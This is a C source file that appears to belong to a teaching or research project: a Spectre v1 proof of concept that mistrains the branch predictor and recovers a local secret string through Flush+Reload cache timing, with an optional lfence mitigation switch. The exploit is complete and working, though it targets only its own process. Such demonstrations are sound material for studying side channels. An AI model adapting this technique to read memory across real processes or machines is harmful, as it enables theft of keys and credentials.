/*
 * spectre.c - Spectre v1 (bounds-check bypass) proof-of-concept.
 *
 * Runs on the local machine only. It mistrains a branch predictor, forces a
 * speculative out-of-bounds read of a local "secret" string, then recovers
 * the bytes through the CPU cache (Flush+Reload).
 *
 * Build: gcc -O2 -Wall -Wextra -march=native src/spectre.c -o build/spectre
 * Run:   ./build/spectre [trials] [threshold_cycles] [--csv file.csv]
 */
#define _GNU_SOURCE
#include "../../common/spectre.h"

#define DEFAULT_TRIALS 2000

/* Volatile so the compiler cannot fold idx < 1 into idx == 0.
 * Aligned to its own page so flushing it does not touch secret_buf and
 * the adjacent-line prefetcher cannot refill it early. */
static volatile size_t bound __attribute__((aligned(4096))) = 1;

/* One cache line (4 KiB apart) per possible byte value: 256 * 4096 = 1 MiB. */
static uint8_t probe_array[N_LINES * STRIDE] __attribute__((aligned(4096)));

/* --- The victim ------------------------------------------------------- */

__attribute__((noinline))
static void victim(size_t idx)
{
    if (idx < bound) {
#ifdef MITIGATE
        /* Speculation barrier: the load cannot issue until the check
         * has really completed, which kills the leak. */
        _mm_lfence();
#endif
        sink = probe_array[(unsigned char)secret_buf[idx] * STRIDE];
    }
}

/* --- One attack attempt ---------------------------------------------- */

static void run_trial(size_t target, struct trial_result *out)
{
    /* 1. Mistrain: valid index, so the branch predictor says "in bounds". */
    for (int r = 0; r < TRAIN_ROUNDS; r++)
        victim(0);

    /* 2. Flush all probe lines, so only a leaked line becomes cached.
     *    Also flush `bound`: the check then waits for a DRAM load before
     *    it can resolve, which widens the speculation window enough for
     *    both dependent loads to complete. */
    for (int i = 0; i < N_LINES; i++)
        _mm_clflush(&probe_array[i * STRIDE]);
    _mm_clflush((void *)&bound);
    _mm_mfence();

    /* 3. Attack: out-of-bounds index. The check mispredicts, the CPU
     *    speculatively executes the body and caches probe_array[secret]. */
    victim(target);
    _mm_mfence();

    /* 4. Flush+Reload: find the two fastest cache lines. */
    reload_top2(probe_array, out);
}

/* --- Main ------------------------------------------------------------- */

int main(int argc, char **argv)
{
    struct options opt;
    uint64_t hit, miss;

    parse_options(argc, argv, DEFAULT_TRIALS, &opt);
    pin_cpu0();

    /* Fault in every probe page before we time anything. */
    for (int i = 0; i < N_LINES; i++)
        probe_array[(size_t)i * STRIDE] = 0;

    calibrate_flush(&probe_array[0], &hit, &miss);
    opt.threshold = pick_threshold(opt.threshold, hit, miss);

    size_t len = strlen(secret_buf);
    FILE *csv = open_csv(opt.csv_path);

    printf("Spectre v1 PoC (bounds-check bypass)\n");
    printf("calibration : cached=%llu cycles, flushed=%llu cycles, threshold=%llu\n",
           (unsigned long long)hit, (unsigned long long)miss,
           (unsigned long long)opt.threshold);
    printf("attacking   : secret_buf[1..%zu], %d trials per byte\n",
           len - 1, opt.trials);
    if (csv != NULL)
        printf("csv         : %s\n", opt.csv_path);
    printf("\n");

    int correct = attack_secret(len, opt.trials, opt.threshold, csv, run_trial);
    if (csv != NULL)
        fclose(csv);

    return (correct == (int)(len - 1)) ? 0 : 1;
}
